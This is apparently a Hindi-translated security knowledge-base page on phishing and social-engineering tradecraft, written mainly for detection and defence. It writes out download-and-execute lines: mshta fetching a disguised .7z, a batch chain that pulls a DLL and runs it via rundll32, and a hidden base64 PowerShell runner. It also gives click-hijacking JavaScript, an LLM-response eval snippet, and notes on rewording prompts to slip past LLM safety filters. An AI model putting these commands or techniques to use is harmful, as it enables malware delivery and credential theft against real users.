## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>उच्च-स्पर्श पहचान से समझौता (हेल्प-डेस्क MFA रीसेट)

आधुनिक घुसपैठ समूह तेजी से ईमेल के ज़रिए लुभाने की तरकीबों को पूरी तरह छोड़कर, MFA को निष्प्रभावी करने के लिए **सीधे सर्विस डेस्क / पहचान-पुनर्प्राप्ति कार्यप्रवाह को निशाना बना रहे हैं**।  यह हमला पूरी तरह से "लिविंग-ऑफ़-द-लैंड" है: एक बार ऑपरेटर के पास वैध क्रेडेंशियल आ जाएँ, तो वह अंतर्निहित एडमिन टूल्स का इस्तेमाल करके आगे बढ़ता है—किसी मैलवेयर की ज़रूरत नहीं होती।<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>हमले का क्रम
1. पीड़ित की जानकारी जुटाएँ 
   * LinkedIn, डेटा लीक, सार्वजनिक GitHub आदि से निजी और कॉर्पोरेट जानकारी जुटाएँ।  
   * उच्च-मूल्य वाली पहचानें (कार्यकारी अधिकारी, IT, वित्त) पहचानें और पासवर्ड / MFA रीसेट करने की **सटीक हेल्प-डेस्क प्रक्रिया** का पता लगाएँ।
2. वास्तविक समय में सोशल इंजीनियरिंग  
   * लक्ष्य का रूप धरकर हेल्प-डेस्क को फ़ोन करें, Teams या चैट करें (अक्सर **नकली कॉलर-ID** या **क्लोन की गई आवाज़** के साथ)।  
   * ज्ञान-आधारित सत्यापन पास करने के लिए पहले से जुटाई गई PII दें।  
   * एजेंट को **MFA सीक्रेट रीसेट करने** या पंजीकृत मोबाइल नंबर पर **SIM-स्वैप** करने के लिए मनाएँ।
3. पहुँच के तुरंत बाद की कार्रवाइयाँ (वास्तविक मामलों में ≤60 मिनट)  
   * किसी भी वेब SSO पोर्टल के ज़रिए पैर जमाएँ।  
   * अंतर्निहित टूल्स का इस्तेमाल करके AD / AzureAD की जानकारी जुटाएँ (कोई बाइनरी फ़ाइल नहीं डाली जाती):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * **WMI**, **PsExec** या ऐसे वैध **RMM** एजेंटों के माध्यम से पार्श्व गति, जिन्हें पहले से ही परिवेश में अनुमति-सूची में शामिल किया गया है।

### <span class="translation-source-anchor" id="detection--mitigation"></span>पहचान और शमन
* हेल्प-डेस्क पहचान पुनर्प्राप्ति को **विशेषाधिकार-प्राप्त कार्रवाई** मानें – इसके लिए अतिरिक्त प्रमाणीकरण और प्रबंधक की स्वीकृति अनिवार्य करें।
* **पहचान ख़तरा पहचान एवं प्रतिक्रिया (ITDR)** / **UEBA** नियम लागू करें, जो इन स्थितियों पर अलर्ट दें:  
  * MFA विधि में बदलाव + नए डिवाइस / भौगोलिक स्थान से प्रमाणीकरण।  
  * उसी प्रिंसिपल का तुरंत उच्चतर विशेषाधिकार प्राप्त करना (उपयोगकर्ता-→-व्यवस्थापक)।  
* हेल्प-डेस्क कॉल रिकॉर्ड करें और किसी भी रीसेट से पहले **पहले से पंजीकृत नंबर पर वापस कॉल** करना अनिवार्य करें।
* **जस्ट-इन-टाइम (JIT) / विशेषाधिकार-प्राप्त पहुँच** लागू करें, ताकि नए रीसेट किए गए खातों को **स्वचालित रूप से** उच्च-विशेषाधिकार वाले टोकन न मिलें।

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>बड़े पैमाने पर धोखे की रणनीति – SEO पॉइज़निंग और “ClickFix” अभियान
आम साइबर अपराधी दल बड़े पैमाने के हमलों से अधिक संसाधन-गहन अभियानों की लागत की भरपाई करते हैं, जिनमें **सर्च इंजन और विज्ञापन नेटवर्क को डिलीवरी चैनल बना दिया जाता है**।<sup>[[6]](#references)</sup>

1. **SEO पॉइज़निंग / मैलवर्टाइज़िंग** के ज़रिए `chromium-update[.]site` जैसे नकली नतीजे को सर्च विज्ञापनों में सबसे ऊपर पहुँचाया जाता है।
2. पीड़ित एक छोटा **प्रथम-चरण लोडर** डाउनलोड करता है (अक्सर JS/HTA/ISO)। Unit 42 ने ये उदाहरण देखे हैं:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. लोडर ब्राउज़र कुकीज़ और क्रेडेंशियल डेटाबेस बाहर भेजता है, फिर एक **गुप्त लोडर** डाउनलोड करता है, जो *रीयल टाइम में* तय करता है कि क्या तैनात करना है:
   * RAT (उदा. AsyncRAT, RustDesk)
   * रैनसमवेयर / वाइपर
   * स्थायित्व घटक (रजिस्ट्री Run कुंजी + शेड्यूल किया गया कार्य)

### <span class="translation-source-anchor" id="hardening-tips"></span>सुरक्षा मज़बूत करने के सुझाव
* नए पंजीकृत डोमेन ब्लॉक करें और ईमेल के साथ-साथ *सर्च-विज्ञापनों* पर भी **उन्नत DNS / URL फ़िल्टरिंग** लागू करें।
* सॉफ़्टवेयर इंस्टॉल करने की अनुमति केवल हस्ताक्षरित MSI / Store पैकेजों को दें; नीति के अनुसार `HTA`, `ISO`, `VBS` को चलने से रोकें।
* ब्राउज़र द्वारा इंस्टॉलर खोलने वाली चाइल्ड प्रक्रियाओं पर निगरानी रखें:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* पहले चरण के लोडरों द्वारा अक्सर दुरुपयोग किए जाने वाले LOLBins की तलाश करें (उदा. `regsvr32`, `curl`, `mshta`)।

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>TDS हैंडऑफ़ के साथ डाउनलोड-बटन क्लिक का अपहरण
कुछ नकली सॉफ़्टवेयर पोर्टल दिखाई देने वाले डाउनलोड `href` को **वास्तविक** GitHub/रिलीज़ URL पर ही रखते हैं, लेकिन JavaScript में उपयोगकर्ता की **पहली** गतिविधि का अपहरण करके पीड़ित को इसके बजाय **ट्रैफ़िक वितरण प्रणाली (TDS)** की श्रृंखला में भेज देते हैं।<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

मुख्य विशेषताएँ:
- हुक आमतौर पर `document` पर **कैप्चर चरण** (`true`) में चलता है, इसलिए यह साइट के हैंडलरों से पहले सक्रिय हो जाता है।
- Chrome अक्सर रीडायरेक्ट को एक वैध **उपयोगकर्ता जेस्चर** से जोड़कर रखने और पॉप-अप अवरोधक को बायपास करने की संभावना बढ़ाने के लिए `click` के बजाय `mousedown` का उपयोग करता है।
- कुछ प्रकार पहले से `about:blank` खोलते हैं या `<a target="_blank">` क्लिक उत्पन्न करते हैं और बाद में ही TDS URL असाइन करते हैं।
- ब्राउज़र-साइड सीमाएँ आम तौर पर `localStorage` में रहती हैं, इसलिए **पहला क्लिक** मैलवेयर तक पहुँच सकता है, जबकि रिफ्रेश/पुनः प्रयास किसी हानिरहित दिखने वाले दृश्यमान लिंक पर लौट जाते हैं।
- TDS रेफ़रर, एंट्री डोमेन, GEO, ब्राउज़र/डिवाइस फ़िंगरप्रिंट, VPN/डेटासेंटर जाँच, क्लिक संदर्भ और प्रति-सत्र काउंटर के आधार पर पहुँच नियंत्रित कर सकता है, जिससे विश्लेषक द्वारा दोहराए गए परीक्षणों के नतीजे अनिश्चित हो जाते हैं।

डिफ़ेंडर के लिए सुझाव:
- **दिखाए गए** `href` की तुलना क्लिक के समय तैयार हुए **वास्तविक** नेविगेशन लक्ष्य से करें।
- ऐसे `document.addEventListener(..., true)` हैंडलरों की तलाश करें जो `window.open`, `about:blank` या कृत्रिम एंकर क्लिक के आसपास `preventDefault()` और `stopImmediatePropagation()` दोनों को कॉल करते हैं।
- हाल ही में पंजीकृत उन सॉफ़्टवेयर-डाउनलोड डोमेनों के समूहों को SEO-विषाक्तीकरण/TDS पैटर्न का मज़बूत संकेत मानें, जो सभी एक ही CloudFront/JS चरण लोड करते हैं।

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>नकली सत्यापन पृष्ठों से ClickFix + संग्रह फ़ाइल जैसे दिखने वाले LOLBAS फ़ेच
कुछ TDS शाखाएँ नकली सत्यापन पृष्ठ (Cloudflare/IUAM शैली) पर पहुँचती हैं, जो पीड़ित को किसी विश्वसनीय Windows बाइनरी को चलाने के लिए कहता है, जैसे:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` प्रतिक्रिया की शुरुआत में मौजूद **HTA/VBScript चलाता है**, भले ही URL किसी `.7z` संग्रह फ़ाइल का रूप क्यों न धरे; जोड़ा गया संग्रह डेटा पूरी तरह भटकाने के लिए हो सकता है।
- बाद के चरणों में अक्सर फ़ाइल प्रकार के बारे में झूठ जारी रहता है (PowerShell के लिए `.rtf`, Python के लिए `.asar`, अतिरिक्त डेटा से भरी बाइनरी वाली ZIP फ़ाइलें), और फिर वे **मैन्युअल PE मैपिंग / मेमोरी में निष्पादन** पर चले जाते हैं।
- यदि आप इनमें से किसी हमलावर श्रृंखला पर प्रतिक्रिया दे रहे हैं, तो **पहली सफल रन से नेटवर्क + मेमोरी** सुरक्षित रखें: बाद के दोहरावों में केवल कोई हानिरहित इंस्टॉलर/SFX पथ दिख सकता है या वे विफल हो सकते हैं, क्योंकि पेलोड/कुंजी जारी करना मूल TDS सत्र से जुड़ा था।

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>ClickFix DLL पहुँचाने की तकनीक (नकली CERT अपडेट)
* लुभाव: राष्ट्रीय CERT सलाह का क्लोन, जिसमें **अपडेट** बटन होता है और चरण-दर-चरण “समाधान” निर्देश दिखते हैं। पीड़ितों से कहा जाता है कि वे एक बैच फ़ाइल चलाएँ, जो DLL डाउनलोड करती है और उसे `rundll32` के ज़रिए निष्पादित करती है।<sup>[[12]](#references)</sup>
* देखी गई सामान्य बैच श्रृंखला:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` पेलोड को `%TEMP%` में रखता है; नेटवर्क विलंब में उतार-चढ़ाव छिपाने के लिए थोड़ी देर रुकता है, फिर `rundll32` निर्यातित एंट्रीपॉइंट (`notepad`) को कॉल करता है।
* DLL होस्ट की पहचान भेजती है और हर कुछ मिनट में C2 से संपर्क करके निर्देश पूछती है। रिमोट टास्किंग **base64-एन्कोडेड PowerShell** के रूप में आती है, जिसे छिपे हुए ढंग से और नीति को बायपास करके चलाया जाता है:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * इससे C2 में लचीलापन बना रहता है (सर्वर DLL अपडेट किए बिना टास्क बदल सकता है) और कंसोल विंडो छिपी रहती हैं। `-WindowStyle Hidden` + `FromBase64String` + `Invoke-Expression` का एक साथ उपयोग करने वाली `rundll32.exe` की PowerShell चाइल्ड प्रक्रियाओं की तलाश करें।
* डिफ़ेंडर DLL लोड होने के बाद `...page.php?tynor=<COMPUTER>sss<USER>` के रूप वाले HTTP(S) कॉलबैक और 5-मिनट के पोलिंग अंतराल खोज सकते हैं।

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>RTB के ज़रिए डिस्प्ले से शुरू होने वाला मैलवर्टाइज़िंग

प्रायोजित खोज परिणाम के विपरीत, जिसके लिए क्लिक करना ज़रूरी है, RTB विज्ञापन किसी वेबसाइट या ऐप में उसका क्रिएटिव रेंडर होते समय तृतीय-पक्ष JavaScript लोड कर सकता है। Citizen Lab ने देखा कि विज्ञापन टैग विज्ञापन पहचानकर्ताओं के साथ एक अलग निर्णय सर्वर को कॉल कर रहे थे। अधिकांश इम्प्रेशन को खाली प्रतिक्रिया मिली; चुनिंदा इम्प्रेशन को JavaScript मिल सकता था। इसलिए रीप्ले के दौरान मिली निर्दोष प्रतिक्रिया से यह साबित नहीं होता कि हर दर्शक को एक ही सामग्री मिली थी।<sup>[[14]](#references)</sup>

यह एक **डिलीवरी तंत्र** है, अपने आप में कोई एक्सप्लॉइट नहीं: विज्ञापन रेंडरिंग संदर्भ में JavaScript चलाने से स्पायवेयर अपने आप इंस्टॉल नहीं होता। अंतर्निहित ब्राउज़र या OS एक्सप्लॉइट का खुलासा नहीं किया गया था, इसलिए केवल किसी विज्ञापन इम्प्रेशन या निर्णय-सर्वर अनुरोध से संक्रमण का प्रमाण नहीं मिलता। RTB लक्ष्यीकरण में पहचानकर्ता-लिंकिंग के पहलू के लिए, [खतरा मॉडलिंग और पहचान पृथक्करण](../../privacy/threat-modeling-and-identity-separation.md) देखें।<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>AI-संवर्धित फ़िशिंग अभियान
हमलावर अब पूरी तरह वैयक्तिकृत जाल और रियल-टाइम संवाद के लिए **LLM और वॉइस-क्लोन API** को एक साथ जोड़ते हैं।

| परत | खतरा पैदा करने वाले द्वारा उपयोग का उदाहरण |
|-------|-----------------------------|
|स्वचालन|बदली हुई शब्दावली और ट्रैकिंग लिंक के साथ 100 हज़ार से अधिक ईमेल/SMS तैयार करके भेजें।|
|जनरेटिव AI|सोशल मीडिया पर सार्वजनिक M&A और अंदरूनी मज़ाक का ज़िक्र करने वाले *एकबारगी* ईमेल तैयार करें; कॉलबैक घोटाले में CEO की डीपफ़ेक आवाज़ का उपयोग करें।|
|एजेंटिक AI|स्वायत्त रूप से डोमेन पंजीकृत करें, ओपन-सोर्स इंटेलिजेंस इकट्ठा करें, और जब पीड़ित क्लिक करे लेकिन क्रेडेंशियल जमा न करे तो अगले चरण के ईमेल तैयार करें।|

**बचाव:**  
• अविश्वसनीय स्वचालन से भेजे गए संदेशों को उजागर करने वाले **डायनेमिक बैनर** जोड़ें (ARC/DKIM विसंगतियों के ज़रिए)।  
• उच्च-जोखिम वाले फ़ोन अनुरोधों के लिए **वॉइस-बायोमेट्रिक चुनौती वाक्यांश** लागू करें।  
• जागरूकता कार्यक्रमों में AI-जनित जाल का लगातार अनुकरण करें—स्थिर टेम्पलेट अब पुराने पड़ चुके हैं।

यह भी देखें – क्रेडेंशियल फ़िशिंग के लिए एजेंटिक ब्राउज़िंग का दुरुपयोग:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

यह भी देखें – सीक्रेट्स की सूची और पहचान के लिए AI एजेंट द्वारा स्थानीय CLI टूल और MCP का दुरुपयोग:

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>फ़िशिंग JavaScript का LLM-सहायता से रनटाइम पर संयोजन (ब्राउज़र में कोड जनरेशन)

हमलावर देखने में निर्दोष HTML भेज सकते हैं और ब्राउज़र में JavaScript बनाने के लिए **रनटाइम पर स्टीलर जनरेट कर सकते हैं**—इसके लिए **विश्वसनीय LLM API** से अनुरोध करके, फिर उसे ब्राउज़र में चला सकते हैं (जैसे `eval` या डायनेमिक `<script>`)।<sup>[[8]](#references)</sup>

1. **प्रॉम्प्ट को अस्पष्टता के लिए इस्तेमाल करना:** एक्सफ़िल्ट्रेशन URL/Base64 स्ट्रिंग को प्रॉम्प्ट में एन्कोड करें; सुरक्षा फ़िल्टरों को चकमा देने और मतिभ्रम कम करने के लिए शब्दावली में बार-बार बदलाव करें।
2. **क्लाइंट-साइड API कॉल:** लोड होने पर, JS किसी सार्वजनिक LLM (Gemini/DeepSeek आदि) या CDN प्रॉक्सी को कॉल करता है; स्थिर HTML में केवल प्रॉम्प्ट/API कॉल मौजूद होता है।
3. **जोड़ें और चलाएँ:** जवाब को जोड़कर निष्पादित करें (हर विज़िट पर बहुरूपी):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **फ़िशिंग/डेटा बाहर भेजना:** जनरेट किया गया कोड प्रलोभन को व्यक्तिगत बनाता है (जैसे, LogoKit टोकन पार्स करना) और क्रेडेंशियल्स को प्रॉम्प्ट में छिपे एंडपॉइंट पर भेजता है।

**बच निकलने की विशेषताएँ**
- ट्रैफ़िक जाने-माने LLM डोमेन या प्रतिष्ठित CDN प्रॉक्सी तक पहुँचता है; कभी-कभी बैकएंड से WebSockets के ज़रिए।
- कोई स्थिर पेलोड नहीं; दुर्भावनापूर्ण JS केवल रेंडर होने के बाद मौजूद होता है।
- गैर-नियतात्मक जनरेशन से हर सेशन के लिए **अनोखे** डेटा चुराने वाले प्रोग्राम बनते हैं।

**पता लगाने के तरीके**
- JS सक्षम करके सैंडबॉक्स चलाएँ; LLM प्रतिक्रियाओं से आए **रनटाइम `eval`/डायनामिक स्क्रिप्ट निर्माण** को फ़्लैग करें।
- LLM API को किए गए फ़्रंट-एंड POST के तुरंत बाद लौटे हुए टेक्स्ट पर `eval`/`Function` के इस्तेमाल की तलाश करें।
- क्लाइंट ट्रैफ़िक में अस्वीकृत LLM डोमेन और उसके बाद क्रेडेंशियल POST होने पर अलर्ट दें।

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>MFA थकान / पुश बॉम्बिंग का प्रकार – ज़बरन रीसेट
पारंपरिक पुश बॉम्बिंग के अलावा, ऑपरेटर हेल्प-डेस्क कॉल के दौरान बस **नया MFA पंजीकरण ज़बरन करवाते हैं** , जिससे उपयोगकर्ता का मौजूदा टोकन अमान्य हो जाता है। इसके बाद लॉगिन का कोई भी प्रॉम्प्ट पीड़ित को वैध दिखाई देता है।

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

AzureAD/AWS/Okta की उन घटनाओं पर नज़र रखें जहाँ **`deleteMFA` + `addMFA`** **कुछ ही मिनटों के भीतर एक ही IP से** होते हैं।



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>क्लिपबोर्ड हाइजैकिंग / पेस्टजैकिंग

हमलावर किसी समझौता किए गए या टाइपोस्क्वैट किए गए वेब पेज से पीड़ित के क्लिपबोर्ड में चुपचाप दुर्भावनापूर्ण कमांड कॉपी कर सकते हैं और फिर उपयोगकर्ता को उन्हें **Win + R**, **Win + X** या टर्मिनल विंडो में पेस्ट करने के लिए बहका सकते हैं। इससे बिना किसी डाउनलोड या अटैचमेंट के मनमाना कोड निष्पादित हो जाता है।


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>मोबाइल फ़िशिंग और दुर्भावनापूर्ण ऐप वितरण (Android और iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>QR के ज़रिए सोशल इंजीनियरिंग करके WhatsApp डिवाइस-लिंकिंग को हाइजैक करना
* एक प्रलोभन पेज (जैसे, मंत्रालय/CERT का नकली “चैनल”) WhatsApp Web/Desktop QR दिखाता है और पीड़ित को उसे स्कैन करने का निर्देश देता है; इससे हमलावर चुपचाप **लिंक किए गए डिवाइस** के रूप में जुड़ जाता है।<sup>[[12]](#references)</sup>
* हमलावर को सेशन हटाए जाने तक चैट/संपर्क देखने की सुविधा तुरंत मिल जाती है। पीड़ितों को बाद में “नया डिवाइस लिंक किया गया” सूचना दिख सकती है; रक्षक उन अनपेक्षित डिवाइस-लिंक घटनाओं की तलाश कर सकते हैं जो अविश्वसनीय QR पेज पर जाने के तुरंत बाद हुई हों।

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>क्रॉलर/सैंडबॉक्स से बचने के लिए मोबाइल-आधारित फ़िशिंग
ऑपरेटर डेस्कटॉप क्रॉलर को अंतिम पेजों तक पहुँचने से रोकने के लिए अपनी फ़िशिंग प्रक्रियाओं को एक साधारण डिवाइस जाँच के पीछे तेज़ी से छिपा रहे हैं। एक आम तरीका छोटा-सा स्क्रिप्ट है, जो टच-सक्षम DOM की जाँच करती है और परिणाम सर्वर एंडपॉइंट पर भेजती है; गैर-मोबाइल क्लाइंट को HTTP 500 (या खाली पेज) मिलता है, जबकि मोबाइल उपयोगकर्ताओं को पूरा फ़्लो दिखाया जाता है।<sup>[[7]](#references)</sup>

न्यूनतम क्लाइंट स्निपेट (सामान्य लॉजिक):

```html
<script src="/static/detect_device.js"></script>
```

`detect_device.js` लॉजिक (सरलीकृत):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

अक्सर देखा जाने वाला सर्वर व्यवहार:
- पहले लोड के दौरान एक सेशन कुकी सेट करता है।
- `POST /detect {"is_mobile":true|false}` स्वीकार करता है।
- जब `is_mobile=false` हो, तो बाद के GET अनुरोधों पर 500 (या प्लेसहोल्डर) लौटाता है; फ़िशिंग सामग्री केवल `true` होने पर दिखाता है।

खतरे की खोज और पहचान संबंधी अनुमानी नियम:
- urlscan क्वेरी: `filename:"detect_device.js" AND page.status:500`
- वेब टेलीमेट्री: `GET /static/detect_device.js` → `POST /detect` → गैर-मोबाइल डिवाइसों के लिए HTTP 500 का क्रम; वैध मोबाइल पीड़ितों के पथों पर आगे का HTML/JS सहित 200 लौटता है।
- उन पेजों को ब्लॉक करें या उनकी बारीकी से जाँच करें जो सामग्री को केवल `ontouchstart` या इसी तरह की डिवाइस-जाँच के आधार पर दिखाते हैं।

बचाव के सुझाव:
- छिपी हुई सामग्री सामने लाने के लिए, मोबाइल-जैसे फ़िंगरप्रिंट और सक्षम JS के साथ क्रॉलर चलाएँ।
- नए पंजीकृत डोमेन पर `POST /detect` के बाद आने वाले संदिग्ध 500 रिस्पॉन्स पर अलर्ट दें।

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>फर्जी साक्षात्कारों में सर्वर-नियंत्रित कैमरा जाँच

एक फर्जी साक्षात्कार पोर्टल कैमरा विफलता को कथित ड्राइवर इंस्टॉल करने का कारण बताकर पेश कर सकता है। एक पोर्टल में, Start बटन `driverStatus` को खाते के सर्वर से प्राप्त करने के **बाद** ही `navigator.mediaDevices.getUserMedia()` को कॉल करता था। जब स्थिति शून्य होती थी, तो यह कैमरा अनुरोध छोड़ देता था, छह सेकंड तक जाँच की स्थिति दिखाता था और फिर संगतता संबंधी त्रुटि प्रदर्शित करता था। असली कैमरा अनुरोध केवल उन खातों के लिए रखा गया था जिन्हें ड्राइवर इंस्टॉल कर चुके के रूप में चिह्नित किया गया था। वीडियो वैकल्पिक था, इसलिए यह विफलता एक झाँसा थी, कोई तकनीकी पूर्वापेक्षा नहीं।<sup>[[15]](#references)</sup>

त्रुटि उम्मीदवारों को “अनुशंसित VS Code कॉन्फ़िगरेशन” वाले पृष्ठ पर भेजती थी। उस पृष्ठ पर ब्राउज़र के user agent के आधार पर प्लेटफ़ॉर्म-विशिष्ट डाउनलोड चुना जाता था और उम्मीदवार को उसे अपने कंप्यूटर पर चलाने का निर्देश दिया जाता था; डाउनलोड किया गया इंस्टॉलर Node लोडर डाउनलोड करके चलाता था। केवल कैमरा पृष्ठ खोलने से यह निष्पादित नहीं होता था। उसी भर्ती प्रक्रिया में एक अलग [बिल्ड-टाइम Tailwind प्लगइन ट्रिगर](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin)।<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [फ़िशिंग में इस्तेमाल किए जाने वाले डोमेन के रूपांतर बनाना (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [फ़िशिंग का पता लगाना: टूल और तकनीकें (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [noVNC का इस्तेमाल करके क्रेडेंशियल चुराएँ और 2FA को बायपास करें (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [EvilnoVNC के ज़रिए सेशन चुराना और 2FA को बायपास करना (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Debian Wheezy पर Postfix के साथ DKIM कैसे इंस्टॉल और कॉन्फ़िगर करें (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [2025 Unit 42 वैश्विक घटना-प्रतिक्रिया रिपोर्ट – सोशल इंजीनियरिंग संस्करण](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [साइलेंट स्मिशिंग – मोबाइल-आधारित फ़िशिंग इन्फ्रास्ट्रक्चर और अनुमानी नियम (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [रनटाइम असेंबली हमलों की अगली सीमा: रियल टाइम में फ़िशिंग JavaScript बनाने के लिए LLM का इस्तेमाल](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [प्रतिरूपण, क्लिक हाइजैकिंग और TDS: मैलवेयर वितरण इकोसिस्टम के भीतर](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Windows.com पर बिटस्क्वैटिंग (रेमी हैक्स)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [बिट-फ़्लिपिंग के ज़रिए Microsoft के windows.com पर ट्रैफ़िक हाइजैक करना (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [प्यार? दरअसल: पाकिस्तान में लक्षित स्पाइवेयर अभियान में फ़र्ज़ी डेटिंग ऐप को बनाया गया लालच](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [ESET GhostChat के IoC और नमूने](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [AdFection का पर्दाफ़ाश: Discover-Tech ने लक्षित विज्ञापनों को ज़ीरो-क्लिक भाड़े के स्पाइवेयर की राह में कैसे बदला](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [JFrog सुरक्षा अनुसंधान - संक्रामक इंटरव्यू - संक्रमण से बस एक इंटरव्यू दूर](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [चेक पॉइंट रिसर्च - जो चमकता है, वह सब सोना नहीं होता](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
